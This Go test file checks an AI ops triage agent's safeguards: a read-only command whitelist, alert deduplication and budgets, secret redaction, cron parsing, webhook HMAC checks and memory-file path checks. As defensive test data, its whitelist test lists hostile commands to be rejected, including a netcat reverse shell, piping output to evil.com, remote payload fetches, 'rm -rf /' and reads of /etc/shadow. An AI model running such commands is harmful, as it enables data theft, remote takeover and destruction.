package aiops

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"
)

func TestWhitelistRejectsAllDangerousCommandsAndAllowsReadOnly(t *testing.T) {
	wl := AIOpsWhitelist{}

	valid := []string{
		"ps aux",
		"ps -ef",
		"ps -eo pid,ppid,comm,%cpu,%mem --sort=-%mem",
		"top -b -n 1",
		"top -l 1 -n 10 -o cpu",
		"top -n 20 -l 1 -o -cpu",
		"free -h",
		"df -h /var",
		"du -sh --max-depth=1 /var/log",
		"ss -tulnp",
		"journalctl -u airtty-netd -n 200 --no-pager",
		"journalctl --lines=50 -p err --since '1 hour ago'",
		"docker ps -a",
		"docker logs --tail 200 api-server",
		"docker logs --tail=100 -t worker_1",
		"dmesg -T --level=err,warn",
		"systemctl status nginx.service --no-pager -n 20",
		"nvidia-smi",
		"nvidia-smi --query-gpu=name,memory.used,memory.total,utilization.gpu --format=csv,noheader,nounits",
		"nvidia-smi -L",
	}
	for _, cmd := range valid {
		argv, err := wl.Validate(cmd)
		if err != nil || len(argv) == 0 {
			t.Errorf("expected valid read-only command %q to pass, got err=%v", cmd, err)
		}
	}

	// 30+ write, destructive, chaining, flag-injection, exfiltration, and traversal attack vectors.
	attacks := []string{
		"",
		"   ",
		"rm -rf /",
		"kill -9 1",
		"systemctl restart nginx",
		"systemctl stop airtty-netd",
		"systemctl start sshd",
		"systemctl daemon-reload",
		"systemctl status --host=root@evil nginx",
		"docker rm -f api",
		"docker exec -it api sh",
		"docker run alpine id",
		"docker stop api",
		"docker inspect api",
		"docker logs -f --tail 50 api",
		"docker logs --tail 201 api",
		"docker logs --tail all api",
		"docker logs api",
		"journalctl -n 201",
		"journalctl -n 10 --rotate",
		"journalctl -n 10 --vacuum-time=1s",
		"journalctl -n 10 --flush",
		"journalctl -f -n 10",
		"journalctl -n 10 --file=/etc/shadow",
		"journalctl",
		"dmesg -c -T",
		"dmesg -C -T",
		"dmesg",
		"nvidia-smi --gpu-reset",
		"nvidia-smi -pm 1",
		"nvidia-smi -pl 100",
		"nvidia-smi -f /tmp/out.txt",
		"nvidia-smi -l 1",
		"top",
		"top -b -n 2",
		"top -l 5",
		"top -l 1 -n 10 -n 50",
		"top -bn1 -n 1",
		"top -b -l 1 -n 1",
		"top -b -b -n 1",
		"ps ef",
		"ps e",
		"ps auxe",
		"ps -ex",
		"ps -efx",
		"ps -eaux",
		"ps -eu",
		"ps -axo pid",
		"ps -o -pid",
		"ps -eo -comm",
		"nvidia-smi -d MEMORY,,POWER",
		"nvidia-smi --query-gpu=-name",
		"docker ps -f -x=1",
		"df --output=-source",
		"dmesg -T -l err,,warn",
		"df -h /var/*",
		"ps aux\u0085",
		"free -s 1",
		"ss --kill",
		"ss -K",
		"du --files0-from=/etc/passwd",
		"df -h /var/../../etc",
		"ps aux; rm -rf /",
		"ps aux && id",
		"ps aux || id",
		"ps aux | nc evil.com 4444",
		"ps aux > /tmp/pwn",
		"ps aux < /etc/passwd",
		"ps `id`",
		"ps $(whoami)",
		"ps ${HOME}",
		"df -h ~/secrets",
		"ps aux\nrm -rf /",
		"ps aux\rid",
		"ps aux\x00id",
		"/bin/ps aux",
		"./ps aux",
		"curl https://evil.example/payload",
		"wget https://evil.example/payload",
		"nc -e /bin/sh 10.0.0.1 9999",
		"ssh root@10.0.0.2",
		"ps 'unclosed quote",
	}
	for _, cmd := range attacks {
		if argv, err := wl.Validate(cmd); err == nil {
			t.Errorf("SECURITY FAILURE: attack vector %q bypassed whitelist as argv=%v", cmd, argv)
		}
	}
}

func TestFlappingAlertOneHourTriggersOnlyOnceAndBudgetAndConcurrency(t *testing.T) {
	engine := NewTriggerEngine(DefaultTriageCooldown, 3)
	base := time.Date(2026, 12, 7, 8, 0, 0, 0, time.UTC)
	now := base
	engine.SetClockForTest(func() time.Time { return now })

	// Scenario A: 60 alerts @ 1/min over 1 hour with same active incidentID -> strictly 1 trigger.
	triggersA := 0
	for m := 0; m < 60; m++ {
		now = base.Add(time.Duration(m) * time.Minute)
		res, err := engine.TryAcquire("node-prod-1", "cpu", "inc-cpu-flap", false, 0, 0)
		if err != nil {
			t.Fatalf("minute %d unexpected err: %v", m, err)
		}
		if res.Allowed {
			triggersA++
			res.Release()
		} else if !res.Deduplicated {
			t.Fatalf("minute %d expected deduplicated=true", m)
		}
	}
	if triggersA != 1 {
		t.Fatalf("expected strictly 1 auto-triage across 60 flapping alerts (with incidentID), got %d", triggersA)
	}

	// Scenario B: 60 alerts @ 1/min over 1 hour with EMPTY incidentID -> ALSO strictly 1 trigger!
	triggersB := 0
	for m := 0; m < 60; m++ {
		now = base.Add(time.Duration(m) * time.Minute)
		res, err := engine.TryAcquire("node-prod-2", "memory", "", false, 0, 0)
		if err != nil {
			t.Fatalf("minute %d empty incident unexpected err: %v", m, err)
		}
		if res.Allowed {
			triggersB++
			res.Release()
		}
	}
	if triggersB != 1 {
		t.Fatalf("expected strictly 1 auto-triage across 60 flapping alerts (empty incidentID), got %d", triggersB)
	}

	// After 31 minutes of silence, a new incident on node-prod-2 is allowed (uses budget 3/3).
	now = base.Add(90 * time.Minute)
	res3, err := engine.TryAcquire("node-prod-2", "memory", "inc-mem-new", false, 0, 0)
	if err != nil || !res3.Allowed {
		t.Fatalf("expected 3rd trigger after quiet window, allowed=%v err=%v", res3.Allowed, err)
	}

	// Max 1 concurrent triage per node blocks overlapping triage while res3 is held.
	if _, err := engine.TryAcquire("node-prod-2", "disk", "inc-disk", true, 0, 0); !errors.Is(err, ErrConcurrentTriageActive) {
		t.Fatalf("expected ErrConcurrentTriageActive, got %v", err)
	}
	res3.Release()

	// Daily budget (3) is now exhausted for auto triggers.
	if _, err := engine.TryAcquire("node-prod-3", "disk", "inc-disk-4", false, 0, 0); !errors.Is(err, ErrDailyBudgetExceeded) {
		t.Fatalf("expected ErrDailyBudgetExceeded, got %v", err)
	}
	// Manual trigger still passes once concurrency is free.
	manualRes, err := engine.TryAcquire("node-prod-3", "disk", "inc-disk-4", true, 0, 0)
	if err != nil || !manualRes.Allowed {
		t.Fatalf("expected manual trigger allowed, got allowed=%v err=%v", manualRes.Allowed, err)
	}
	manualRes.Release()
}

func TestRunTriagePolicyGateAndRedaction(t *testing.T) {
	// Hard block when AllowReadOnlyTriageAgent == false.
	if _, err := RunTriage(context.Background(), TriageRequest{
		NodeID:                   "node-1",
		MetricKind:               "memory",
		Commands:                 []string{"free -h"},
		AllowReadOnlyTriageAgent: false,
	}, nil); !errors.Is(err, ErrTriagePolicyDisabled) {
		t.Fatalf("expected ErrTriagePolicyDisabled, got %v", err)
	}

	// Dangerous command rejected before executing ANY command.
	executed := 0
	_, err := RunTriage(context.Background(), TriageRequest{
		NodeID:                   "node-1",
		MetricKind:               "memory",
		Commands:                 []string{"free -h", "rm -rf /tmp/x"},
		AllowReadOnlyTriageAgent: true,
	}, func(_ context.Context, _ []string) (string, error) {
		executed++
		return "ok", nil
	})
	if !errors.Is(err, ErrCommandRejected) || executed != 0 {
		t.Fatalf("expected ErrCommandRejected with 0 executed commands, got err=%v executed=%d", err, executed)
	}

	// Exceeding maxToolRounds (cap 8) rejected.
	nine := make([]string, 9)
	for i := range nine {
		nine[i] = "free -h"
	}
	if _, err := RunTriage(context.Background(), TriageRequest{
		NodeID:                   "node-1",
		MetricKind:               "memory",
		Commands:                 nine,
		AllowReadOnlyTriageAgent: true,
		MaxToolRounds:            99, // must clamp to 8
	}, nil); !errors.Is(err, ErrToolRoundLimitExceeded) {
		t.Fatalf("expected ErrToolRoundLimitExceeded, got %v", err)
	}

	// Valid read-only triage produces redacted card & requiresEd25519Approval=true, executed=false.
	card, err := RunTriage(context.Background(), TriageRequest{
		NodeID:                   "node-1",
		MetricKind:               "memory",
		IncidentID:               "inc-oom-1",
		Commands:                 []string{"free -h", "dmesg -T --level=err"},
		SampleLogs:               []string{"Authorization: Bearer topsecretvalue1234567890"},
		AllowReadOnlyTriageAgent: true,
	}, func(_ context.Context, argv []string) (string, error) {
		if argv[0] == "dmesg" {
			return "kernel: Out of memory: Killed process 42 token=sk-live-secret1234567890", nil
		}
		return "Mem: 16Gi total, 128Mi free", nil
	})
	if err != nil {
		t.Fatalf("RunTriage failed: %v", err)
	}
	if card.ToolRoundsUsed != 2 || card.Confidence <= 0 || card.Confidence > 1 {
		t.Fatalf("unexpected card metrics: rounds=%d conf=%v", card.ToolRoundsUsed, card.Confidence)
	}
	joined := strings.Join(card.EvidenceLogs, "\n")
	if strings.Contains(joined, "sk-live-secret") || strings.Contains(joined, "topsecretvalue") {
		t.Fatalf("card leaked unredacted secret: %s", joined)
	}
	if len(card.SuggestedFixCommands) == 0 {
		t.Fatal("expected at least one suggested fix command")
	}
	for _, fix := range card.SuggestedFixCommands {
		if !fix.RequiresEd25519Approval || fix.Executed {
			t.Fatalf("fix suggestion violated safety invariant: %+v", fix)
		}
	}

	// UnmarshalJSON MUST force requiresEd25519Approval=true and executed=false even if tampered.
	var tamperedFix AIOpsFixSuggestion
	if err := json.Unmarshal([]byte(`{"command":"reboot","riskLevel":"critical","requiresEd25519Approval":false,"executed":true}`), &tamperedFix); err != nil {
		t.Fatalf("unmarshal tampered fix: %v", err)
	}
	if !tamperedFix.RequiresEd25519Approval || tamperedFix.Executed {
		t.Fatalf("SECURITY FAILURE: UnmarshalJSON allowed bypass: %+v", tamperedFix)
	}
	// MarshalJSON MUST also force requiresEd25519Approval=true and executed=false.
	marshaledFix, err := json.Marshal(AIOpsFixSuggestion{Command: "reboot", RiskLevel: "critical", RequiresEd25519Approval: false, Executed: true})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(marshaledFix), `"requiresEd25519Approval":true`) || !strings.Contains(string(marshaledFix), `"executed":false`) {
		t.Fatalf("SECURITY FAILURE: MarshalJSON allowed bypass: %s", string(marshaledFix))
	}

	// All 4 outbound webhook formatters produce valid JSON with zero raw secrets.
	for _, ch := range []OutboundChannel{ChannelSlack, ChannelFeishu, ChannelDingTalk, ChannelGeneric} {
		raw, ferr := FormatOutboundWebhook(ch, card)
		if ferr != nil {
			t.Fatalf("FormatOutboundWebhook(%s): %v", ch, ferr)
		}
		if !json.Valid(raw) {
			t.Fatalf("invalid JSON from %s formatter: %s", ch, string(raw))
		}
		if strings.Contains(string(raw), "sk-live-secret") || strings.Contains(string(raw), "topsecretvalue") {
			t.Fatalf("outbound %s webhook leaked secret: %s", ch, string(raw))
		}
	}
	if _, err := FormatOutboundWebhook("telegram", card); !errors.Is(err, ErrUnsupportedChannel) {
		t.Fatalf("expected ErrUnsupportedChannel, got %v", err)
	}
}

func TestCronParserAndEdgeCases(t *testing.T) {
	sched, err := ParseCron("*/15 9-17 * * 1-5")
	if err != nil {
		t.Fatalf("ParseCron failed: %v", err)
	}
	mon := time.Date(2026, 12, 7, 9, 15, 0, 0, time.UTC) // Monday
	if !sched.Matches(mon) {
		t.Fatalf("expected %v to match", mon)
	}
	sat := time.Date(2026, 12, 12, 9, 15, 0, 0, time.UTC) // Saturday
	if sched.Matches(sat) {
		t.Fatalf("expected Saturday %v NOT to match", sat)
	}
	next, err := sched.NextAfter(time.Date(2026, 12, 7, 9, 16, 0, 0, time.UTC))
	if err != nil || next.Hour() != 9 || next.Minute() != 30 {
		t.Fatalf("unexpected NextAfter: %v (err=%v)", next, err)
	}

	// Sunday alias 7 == 0.
	sunSched, err := ParseCron("0 3 * * 7")
	if err != nil {
		t.Fatalf("Sunday=7 failed: %v", err)
	}
	if !sunSched.Matches(time.Date(2026, 12, 13, 3, 0, 0, 0, time.UTC)) {
		t.Fatal("expected Sunday 03:00 to match dow=7")
	}

	// Impossible date Feb 31 terminates cleanly without hanging.
	feb31, err := ParseCron("0 0 31 2 *")
	if err != nil {
		t.Fatalf("parse feb 31: %v", err)
	}
	if _, err := feb31.NextAfter(mon); !errors.Is(err, ErrInvalidCron) {
		t.Fatalf("expected ErrInvalidCron for impossible Feb 31, got %v", err)
	}

	badExprs := []string{
		"",
		"* * * *",
		"* * * * * *",
		"60 * * * *",
		"* 24 * * *",
		"* * 0 * *",
		"* * 32 * *",
		"* * * 13 *",
		"* * * * 8",
		"*/0 * * * *",
		"10-5 * * * *",
		"5/2 * * * *",
		"1,,2 * * * *",
		"0 0 * * *\n",
		strings.Repeat("1,", 35) + "2 * * * *",
	}
	for _, expr := range badExprs {
		if _, err := ParseCron(expr); !errors.Is(err, ErrInvalidCron) {
			t.Errorf("expected invalid cron %q rejected, got err=%v", expr, err)
		}
	}
}

func TestWebhookHMACAndReplayGuard(t *testing.T) {
	secret := "whsec_test_super_secret_key"
	body := []byte(`{"action":"opened","alert":"high_cpu"}`)
	digest := ComputeWebhookHMAC(secret, body)

	if err := VerifyGitHubWebhookHMAC(secret, body, "sha256="+digest); err != nil {
		t.Fatalf("valid GitHub HMAC rejected: %v", err)
	}
	if err := VerifyGitHubWebhookHMAC("", body, "sha256="+digest); !errors.Is(err, ErrWebhookSecretMissing) {
		t.Fatalf("expected ErrWebhookSecretMissing, got %v", err)
	}
	if err := VerifyGitHubWebhookHMAC(secret, body, digest); !errors.Is(err, ErrWebhookSignatureBad) {
		t.Fatalf("expected missing sha256= prefix rejected, got %v", err)
	}
	if err := VerifyGitHubWebhookHMAC(secret, []byte(`{"tampered":true}`), "sha256="+digest); !errors.Is(err, ErrWebhookSignatureBad) {
		t.Fatalf("expected tampered GitHub payload rejected, got %v", err)
	}

	if err := VerifySentryWebhookHMAC(secret, body, digest); err != nil {
		t.Fatalf("valid Sentry HMAC rejected: %v", err)
	}
	if err := VerifySentryWebhookHMAC(secret, body, "sha256="+digest); !errors.Is(err, ErrWebhookSignatureBad) {
		t.Fatalf("expected Sentry prefixed sig rejected, got %v", err)
	}

	guard := NewWebhookReplayGuard(time.Hour, 5*time.Minute)
	now := time.Date(2026, 12, 7, 12, 0, 0, 0, time.UTC)
	if err := guard.CheckAndRemember("github", "deliv-1", now.Unix(), now); err != nil {
		t.Fatalf("first delivery rejected: %v", err)
	}
	if err := guard.CheckAndRemember("github", "deliv-1", now.Unix(), now.Add(time.Second)); !errors.Is(err, ErrWebhookReplay) {
		t.Fatalf("replayed delivery must fail: %v", err)
	}
	if err := guard.CheckAndRemember("sentry", "deliv-old", now.Add(-6*time.Minute).Unix(), now); !errors.Is(err, ErrWebhookTimestampSkew) {
		t.Fatalf("stale timestamp must fail: %v", err)
	}
	if err := guard.CheckAndRemember("sentry", "deliv-neg", -10, now); !errors.Is(err, ErrWebhookTimestampSkew) {
		t.Fatalf("negative timestamp must fail: %v", err)
	}
}

func TestMemoryStoreRedactionBoundsAndSymlinkRejection(t *testing.T) {
	dir := t.TempDir()
	ms := NewMemoryStore(dir)

	if err := ms.WriteSoul("# Soul\nRead-only SRE helper token=ghp_1234567890abcdef1234567890\n-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0\nSECRETBODYLINE\n-----END PRIVATE KEY-----\n"); err != nil {
		t.Fatalf("WriteSoul: %v", err)
	}
	soul, err := ms.ReadSoul()
	if err != nil {
		t.Fatalf("ReadSoul: %v", err)
	}
	if strings.Contains(soul, "ghp_1234567890") || strings.Contains(soul, "SECRETBODYLINE") {
		t.Fatalf("SOUL.md leaked secret or PEM body: %s", soul)
	}
	cnt, err := ms.AppendMemory("Observed spike with sk-live-secret1234567890abcd")
	if err != nil || cnt != 1 {
		t.Fatalf("AppendMemory: cnt=%d err=%v", cnt, err)
	}
	mem, err := ms.ReadMemory()
	if err != nil || strings.Contains(mem, "sk-live-secret") {
		t.Fatalf("MEMORY.md leaked secret or err=%v: %s", err, mem)
	}

	for _, bad := range []string{"../SOUL.md", "/etc/passwd", "sub/SOUL.md", "NOTES.md", "MEMORY.md\x00"} {
		if _, err := ms.ReadNamed(bad); !errors.Is(err, ErrInvalidMemoryPath) {
			t.Errorf("expected ErrInvalidMemoryPath for %q, got %v", bad, err)
		}
	}

	// Exceeding 64 KiB rejected.
	if err := ms.WriteSoul(strings.Repeat("a", MaxMemoryFileBytes+10)); !errors.Is(err, ErrMemoryTooLarge) {
		t.Fatalf("expected ErrMemoryTooLarge, got %v", err)
	}

	if runtime.GOOS != "windows" {
		info, err := os.Stat(filepath.Join(dir, SoulFileName))
		if err != nil || info.Mode().Perm() != 0o600 {
			t.Fatalf("expected 0600 on SOUL.md, got perm=%v err=%v", info.Mode().Perm(), err)
		}
		escapeTarget := filepath.Join(t.TempDir(), "escape.md")
		_ = os.WriteFile(escapeTarget, []byte("secret"), 0o600)
		symDir := t.TempDir()
		_ = os.Symlink(escapeTarget, filepath.Join(symDir, SoulFileName))
		symMS := NewMemoryStore(symDir)
		if _, err := symMS.ReadSoul(); !errors.Is(err, ErrSymlinkForbidden) {
			t.Fatalf("expected ErrSymlinkForbidden reading symlink SOUL.md, got %v", err)
		}
		if err := symMS.WriteSoul("blocked"); !errors.Is(err, ErrSymlinkForbidden) {
			t.Fatalf("expected ErrSymlinkForbidden writing symlink SOUL.md, got %v", err)
		}
	}
}
